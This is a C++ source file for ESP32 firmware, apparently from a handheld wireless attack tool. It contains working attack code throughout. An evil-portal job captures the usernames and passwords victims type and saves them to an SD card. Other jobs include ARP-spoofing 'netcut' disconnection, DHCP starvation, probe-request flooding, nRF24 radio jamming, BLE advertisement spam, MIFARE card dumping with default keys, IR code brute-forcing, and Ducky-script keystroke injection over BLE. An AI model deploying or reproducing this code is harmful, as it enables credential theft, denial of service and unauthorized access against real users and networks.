#include "common.h"
#include "rf.h"

static bool bActive = false;
static String bMethod, bResult;
static unsigned long bT0 = 0, bLast = 0;
static int bSec = 0, bCount = 0;
static uint8_t bCh = 1;
static IPAddress bIp;

static void txRaw(const uint8_t* p, int len) { esp_wifi_80211_tx(WIFI_IF_STA, p, len, false); }

static void sendMgmt(uint8_t sub, const uint8_t* dst, const uint8_t* ssid, uint8_t slen, uint8_t ch) {
    uint8_t f[96];
    uint8_t src[6] = {0x02,(uint8_t)random(256),(uint8_t)random(256),(uint8_t)random(256),(uint8_t)random(256),(uint8_t)random(256)};
    f[0] = (sub << 4); f[1] = 0x00; f[2] = 0; f[3] = 0;
    memcpy(f + 4, dst, 6); memcpy(f + 10, src, 6); memcpy(f + 16, dst, 6);
    int i = 24;
    if (slen) { f[i++] = 0x00; f[i++] = slen; memcpy(f + i, ssid, slen); i += slen; }
    uint8_t rates[] = {0x01,0x04,0x82,0x84,0x8b,0x96};
    memcpy(f + i, rates, sizeof(rates)); i += sizeof(rates);
    if (ch) { f[i++] = 0x03; f[i++] = 0x01; f[i++] = ch; }
    txRaw(f, i);
}

static void buildDataHdr(uint8_t* f, const uint8_t* dst, const uint8_t* src, const uint8_t* bssid) {
    f[0] = 0x08; f[1] = 0x01; f[2] = 0; f[3] = 0;
    memcpy(f + 4, dst, 6); memcpy(f + 10, src, 6); memcpy(f + 16, bssid, 6);
    const uint8_t snap[8] = {0xAA,0xAA,0x03,0x00,0x00,0x00,0x08,0x00};
    memcpy(f + 24, snap, 8);
}

static void sendArp(const uint8_t* bssid, const uint8_t* src, IPAddress sip, IPAddress tip, bool reply, const uint8_t* dstMac) {
    uint8_t f[64];
    uint8_t bcast[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
    buildDataHdr(f, dstMac ? dstMac : bcast, src, bssid);
    uint8_t* a = f + 32;
    a[0] = 0x00; a[1] = 0x01; a[2] = 0x08; a[3] = 0x00; a[4] = 6; a[5] = 4;
    a[6] = 0x00; a[7] = reply ? 0x02 : 0x01;
    memcpy(a + 8, src, 6);
    a[14] = sip[0]; a[15] = sip[1]; a[16] = sip[2]; a[17] = sip[3];
    if (reply) memcpy(a + 18, dstMac, 6); else memset(a + 18, 0, 6);
    a[24] = tip[0]; a[25] = tip[1]; a[26] = tip[2]; a[27] = tip[3];
    txRaw(f, 60);
}

static void sendDhcpDiscover(const uint8_t* bssid, const uint8_t* mac) {
    uint8_t f[340];
    uint8_t bcast[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
    buildDataHdr(f, bcast, mac, bssid);
    uint8_t* ip = f + 32;
    memset(ip, 0, 20 + 8 + 240);
    ip[0] = 0x45; ip[2] = 0x01; ip[3] = 0x48; ip[8] = 64; ip[9] = 17;
    ip[16] = 255; ip[17] = 255; ip[18] = 255; ip[19] = 255;
    ip[20] = 0; ip[21] = 68; ip[22] = 0; ip[23] = 67;
    ip[24] = 0x01; ip[25] = 0x1C;
    uint8_t* d = ip + 28;
    d[0] = 1; d[1] = 1; d[2] = 6;
    memcpy(d + 28, mac, 6);
    d[236] = 0x63; d[237] = 0x82; d[238] = 0x53; d[239] = 0x63;
    d[240] = 53; d[241] = 1; d[242] = 1; d[243] = 255;
    txRaw(f, 32 + 28 + 244);
}

static uint8_t staMacs[60][6];
static int staCount = 0;
static uint8_t ourBssid[6];

static bool staExists(const uint8_t* m) {
    for (int i = 0; i < staCount; i++) if (!memcmp(staMacs[i], m, 6)) return true;
    return false;
}

static void sniffStaCb(void* buf, wifi_promiscuous_pkt_type_t type) {
    if (type != WIFI_PKT_MGMT) return;
    wifi_promiscuous_pkt_t* p = (wifi_promiscuous_pkt_t*)buf;
    const uint8_t* m = p->payload + 10;
    if (!memcmp(m, ourBssid, 6)) return;
    if (m[0] & 0x01) return;
    if (staCount < 60 && !staExists(m)) { memcpy(staMacs[staCount], m, 6); staCount++; }
}

static DNSServer dns;
static WebServer portal(80);
static int portalHits = 0;

static void portalRoot() {
    portalHits++;
    String body;
    if (SD.exists("/portal.html")) {
        File f = SD.open("/portal.html");
        while (f.available()) body += (char)f.read();
        f.close();
    } else {
        body = F("<!doctype html><meta name=viewport content='width=device-width'>"
                 "<style>body{font-family:sans-serif;margin:2em}</style><h2>Wi-Fi</h2>"
                 "<form method=POST action=/login><input name=u placeholder=Usuario><p>"
                 "<input name=p type=password placeholder=Password><p><button>Conectar</button></form>");
    }
    portal.send(200, "text/html", body);
}

static void portalLogin() {
    portalHits++;
    if (sdMounted) {
        File f = SD.open("/portal.log", FILE_APPEND);
        f.print(String(millis()) + "," + portal.arg("u") + "," + portal.arg("p") + "\n");
        f.close();
    }
    portal.send(200, "text/html", F("<h2>Conectado</h2>"));
}

static uint8_t spectrum[126];

static bool wifiJobStart(const String& m, const String& params) {
    JsonDocument p;
    if (params.length()) deserializeJson(p, params);
    if (m == "sta_scan") {
        staCount = 0;
        if (WiFi.BSSID()) memcpy(ourBssid, WiFi.BSSID(), 6); else memset(ourBssid, 0xFF, 6);
        WiFi.disconnect(); WiFi.mode(WIFI_STA);
        esp_wifi_set_promiscuous_rx_cb(&sniffStaCb);
        esp_wifi_set_promiscuous(true);
        esp_wifi_set_channel(p["ch"] | 1, WIFI_SECOND_CHAN_NONE);
    } else if (m == "probe_spam") {
        WiFi.disconnect(); WiFi.mode(WIFI_STA);
        esp_wifi_set_promiscuous(true);
        esp_wifi_set_channel(p["ch"] | 1, WIFI_SECOND_CHAN_NONE);
    } else if (m == "dhcp_starve") {
        if (!wifiConnected) { bResult = errr(503, "sin red"); bActive = false; return true; }
        esp_wifi_set_promiscuous(true);
    } else if (m == "evil_portal") {
        server.stop();
        WiFi.mode(WIFI_AP);
        WiFi.softAP(String(p["ssid"] | "FreeWiFi").c_str());
        dns.start(53, "*", WiFi.softAPIP());
        portal.on("/", portalRoot);
        portal.on("/login", HTTP_POST, portalLogin);
        portal.onNotFound(portalRoot);
        portal.begin();
        portalHits = 0;
    } else if (m == "arp_scan") {
        uint8_t ch = WiFi.channel() ? WiFi.channel() : 1;
        if (WiFi.BSSID()) memcpy(ourBssid, WiFi.BSSID(), 6); else memset(ourBssid, 0xFF, 6);
        WiFi.disconnect(); WiFi.mode(WIFI_STA);
        esp_wifi_set_promiscuous(true);
        esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    } else if (m == "netcut") {
        if (!wifiConnected) { bResult = errr(503, "sin red"); bActive = false; return true; }
        bIp.fromString(String(p["target"] | ""));
        esp_wifi_set_promiscuous(true);
        esp_wifi_set_channel(WiFi.channel(), WIFI_SECOND_CHAN_NONE);
    } else return false;
    return true;
}

static bool wifiJobTick() {
    bool over = bSec > 0 && (millis() - bT0) >= (unsigned long)(bSec * 1000);

    if (bMethod == "sta_scan") {
        if (bCount % 25 == 0) esp_wifi_set_channel((bCh++ % 13) + 1, WIFI_SECOND_CHAN_NONE);
        bCount++;
        delay(20);
    } else if (bMethod == "probe_spam") {
        uint8_t bcast[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
        char ssid[33];
        int l = random(5, 30);
        for (int i = 0; i < l; i++) ssid[i] = "abcdefghijklmnopqrstuvwxyz0123456789"[random(36)];
        sendMgmt(0x04, bcast, (uint8_t*)ssid, l, bCh);
        bCount++;
        delay(12);
    } else if (bMethod == "dhcp_starve") {
        uint8_t mac[6] = {0x02,(uint8_t)random(256),(uint8_t)random(256),(uint8_t)random(256),(uint8_t)random(256),(uint8_t)random(256)};
        sendDhcpDiscover(WiFi.BSSID(), mac);
        bCount++;
        delay(20);
    } else if (bMethod == "evil_portal") {
        dns.processNextRequest();
        portal.handleClient();
        delay(5);
    } else if (bMethod == "arp_scan") {
        IPAddress me = WiFi.localIP();
        IPAddress t(me[0], me[1], me[2], bCount + 1);
        uint8_t mac[6] = {0x02,(uint8_t)random(256),(uint8_t)random(256),(uint8_t)random(256),(uint8_t)random(256),(uint8_t)random(256)};
        uint8_t bcast[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
        sendArp(ourBssid, mac, me, t, false, bcast);
        bCount++;
        if (bCount >= 254) over = true;
        delay(25);
    } else if (bMethod == "netcut") {
        IPAddress gw = WiFi.gatewayIP();
        uint8_t mac[6];
        if (WiFi.BSSID()) memcpy(mac, WiFi.BSSID(), 6); else memset(mac, 0xFF, 6);
        uint8_t tmac[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
        sendArp(mac, mac, gw, bIp, true, tmac);
        sendArp(mac, mac, bIp, gw, true, tmac);
        bCount++;
        delay(300);
    } else return false;

    if (keyExit() || over) {
        if (bMethod == "evil_portal") {
            dns.stop(); portal.stop(); WiFi.softAPdisconnect(true);
            bResult = okr(",\"hits\":" + String(portalHits));
            server.begin();
        } else if (bMethod == "sta_scan") {
            String list; char h[20];
            for (int i = 0; i < staCount; i++) {
                snprintf(h, sizeof(h), "%02X:%02X:%02X:%02X:%02X:%02X,", staMacs[i][0],staMacs[i][1],staMacs[i][2],staMacs[i][3],staMacs[i][4],staMacs[i][5]);
                list += h;
            }
            bResult = okr(",\"count\":" + String(staCount) + ",\"macs\":\"" + list + "\"");
        } else {
            bResult = okr(",\"count\":" + String(bCount));
        }
        if (bMethod != "evil_portal") {
            esp_wifi_set_promiscuous(false);
            esp_wifi_set_promiscuous_rx_cb(NULL);
            restoreWifi();
        }
        bActive = false;
        return true;
    }
    return false;
}

static bool rfJobStart(const String& m, const String& params) {
    JsonDocument p;
    if (params.length()) deserializeJson(p, params);
    if (m == "cc_rx" || m == "cc_spectrum") {
        if (!ccInit()) { bResult = errr(503, "sin cc1101"); bActive = false; return true; }
        ccSetup();
    } else if (m == "nrf_jam" || m == "nrf_spectrum") {
        if (!nrfBegin()) { bResult = errr(503, "sin nrf24"); bActive = false; return true; }
        if (m == "nrf_jam") nrf->startConstCarrier(RF24_PA_MAX, 45);
    } else if (m == "rfid_dump") {
        if (!rfidBegin()) { bResult = errr(503, "sin mfrc522"); bActive = false; return true; }
    } else if (m == "ir_brute") {
        bCount = p["start"] | 0;
    } else if (m == "ble_spam") {
        bleKeyboard.end();
        delay(200);
        BLEAdvertising* adv = BLEDevice::getAdvertising();
        adv->setMinInterval(32); adv->setMaxInterval(48);
    } else if (m == "bad_ble") {
        if (!bleKeyboard.isConnected()) { bResult = errr(503, "hid no emparejado"); bActive = false; return true; }
    } else return false;
    return true;
}

static bool rfJobTick() {
    bool over = bSec > 0 && (millis() - bT0) >= (unsigned long)(bSec * 1000);

    if (bMethod == "cc_spectrum") {
        for (int i = 0; i < 3; i++) {
            ccFreq(300.0f + (bCh * 1.0f) * (628.0f / 128.0f));
            ccWrite(0x34, 0);
            spectrum[bCh] = ccRead(0x34);
            if (++bCh >= 126) { bCh = 0; over = true; }
        }
        delay(5);
    } else if (bMethod == "cc_rx") {
        if (digitalRead(CC_GDO0)) bCount++;
        delay(2);
    } else if (bMethod == "nrf_spectrum") {
        for (int i = 0; i < 4; i++) {
            nrf->setChannel(bCh + 2);
            nrf->startListening();
            delayMicroseconds(170);
            spectrum[bCh] = nrf->testRPD() ? 200 : 0;
            if (++bCh >= 126) { bCh = 0; over = true; }
        }
        delay(2);
    } else if (bMethod == "nrf_jam") {
        nrf->setChannel((bCh++ % 80) + 2);
        delay(12);
    } else if (bMethod == "rfid_dump") {
        if (rfid->PICC_IsNewCardPresent() && rfid->PICC_ReadCardSerial()) {
            String u;
            for (byte i = 0; i < rfid->uid.size; i++) { char h[4]; snprintf(h, sizeof(h), "%02X", rfid->uid.uidByte[i]); u += h; }
            MFRC522::MIFARE_Key key;
            for (byte i = 0; i < 6; i++) key.keyByte[i] = 0xFF;
            uint8_t buf[18]; uint8_t len = 18; String data;
            for (byte s = 0; s < 16; s++) {
                if (rfid->PCD_Authenticate(MFRC522::PICC_CMD_MF_AUTH_KEY_A, s, &key, &(rfid->uid)) != MFRC522::STATUS_OK) break;
                if (rfid->MIFARE_Read(s, buf, &len) == MFRC522::STATUS_OK)
                    for (int i = 0; i < 16; i++) data += String(buf[i], HEX) + ",";
            }
            bResult += "{\"uid\":\"" + u + "\",\"data\":\"" + data + "\"},";
            rfid->PICC_HaltA();
            bCount++;
        }
        delay(120);
    } else if (bMethod == "ir_brute") {
        for (int i = 0; i < 4; i++) { irsend.sendNEC(irsend.encodeNEC(bCount, 0x10EF)); bCount++; delay(60); }
    } else if (bMethod == "ir_tvbgone") {
        static const uint32_t codes[] = {
            0x20DF10EF, 0x10EF20DF, 0xE0E040BF, 0xE0E0E01F, 0x61A0F00F, 0x61DCFA05,
            0x2FD08F7, 0x40BF12ED, 0xC0E0E01F, 0xFB04F708, 0x9A6512ED, 0xA25D5AA5
        };
        for (uint32_t c : codes) { irsend.sendNEC(c, 32); bCount++; delay(90); if (keyExit()) break; }
    } else if (bMethod == "ble_spam") {
        static const uint8_t* pl[] = {
            (const uint8_t*)"\x4C\x00\x07\x19\x07\x02\x20\x75\xAA\x30\x01\x00\x00\x45\x12\x12\x12",
            (const uint8_t*)"\x75\x00\x01\x00\x02\x00\x01\x01\xFF\x00\x00\x43\x02",
            (const uint8_t*)"\x06\x00\x03\x03\x0F\x18"
        };
        static const uint8_t ln[] = {18, 13, 6};
        if (millis() - bLast > 180) {
            bLast = millis();
            BLEAdvertising* adv = BLEDevice::getAdvertising();
            adv->stop();
            BLEAdvertisementData dd;
            uint8_t i = bCount % 3;
            dd.setManufacturerData(std::string((const char*)pl[i], ln[i]));
            adv->setAdvertisementData(dd);
            adv->start();
            bCount++;
        }
        delay(20);
    } else if (bMethod == "bad_ble") {
        if (!SD.exists("/ducky.txt")) { bResult = errr(404, "sin /ducky.txt"); bActive = false; return true; }
        File f = SD.open("/ducky.txt");
        for (int i = 0; i < bCount; i++) f.readStringUntil('\n');
        String l = f.readStringUntil('\n'); f.close();
        if (!l.length()) over = true;
        else {
            l.trim();
            if (l.startsWith("STRING ")) bleKeyboard.print(l.substring(7));
            else if (l.startsWith("DELAY ")) delay(l.substring(6).toInt());
            else if (l == "ENTER") bleKeyboard.write(KEY_RETURN);
            else if (l == "TAB") bleKeyboard.write(KEY_TAB);
            else if (l.startsWith("GUI ")) { bleKeyboard.press(KEY_LEFT_GUI); bleKeyboard.press(l[4]); bleKeyboard.releaseAll(); }
            bCount++;
        }
        delay(40);
    } else return false;

    if (keyExit() || over) {
        if (bMethod == "cc_spectrum" || bMethod == "nrf_spectrum") {
            String s;
            for (int i = 0; i < 126; i++) s += String(spectrum[i]) + ",";
            bResult = okr(",\"bins\":\"" + s + "\"");
        } else {
            bResult = okr(",\"count\":" + String(bCount));
        }
        esp_wifi_set_promiscuous(false);
        esp_wifi_set_promiscuous_rx_cb(NULL);
        if (bMethod == "nrf_jam" && nrf) nrf->stopConstCarrier();
        if (bMethod == "ble_spam") { BLEDevice::getAdvertising()->stop(); delay(120); bleKeyboard.begin(); }
        bActive = false;
        return true;
    }
    return false;
}

bool hwIsJob(const String& m) {
    return m == "sta_scan" || m == "probe_spam" || m == "dhcp_starve" || m == "evil_portal" ||
           m == "arp_scan" || m == "netcut" || m == "cc_rx" || m == "cc_spectrum" ||
           m == "nrf_jam" || m == "nrf_spectrum" || m == "rfid_dump" || m == "ir_brute" ||
           m == "ir_tvbgone" || m == "bad_ble" || m == "ble_spam";
}

bool hwJobStart(const String& m, const String& params) {
    if (!hwIsJob(m)) return false;
    JsonDocument p;
    if (params.length()) deserializeJson(p, params);
    bMethod = m; bResult = ""; bActive = true;
    bT0 = millis(); bLast = 0; bCount = 0; bCh = 1;
    bSec = p["sec"] | 20;
    if (wifiJobStart(m, params)) return true;
    if (rfJobStart(m, params)) return true;
    bResult = errr(404, "job");
    bActive = false;
    return true;
}

bool hwJobTick() {
    if (!bActive) return true;
    if (wifiJobTick()) return true;
    if (rfJobTick()) return true;
    return false;
}

String hwJobResult() { return bResult; }
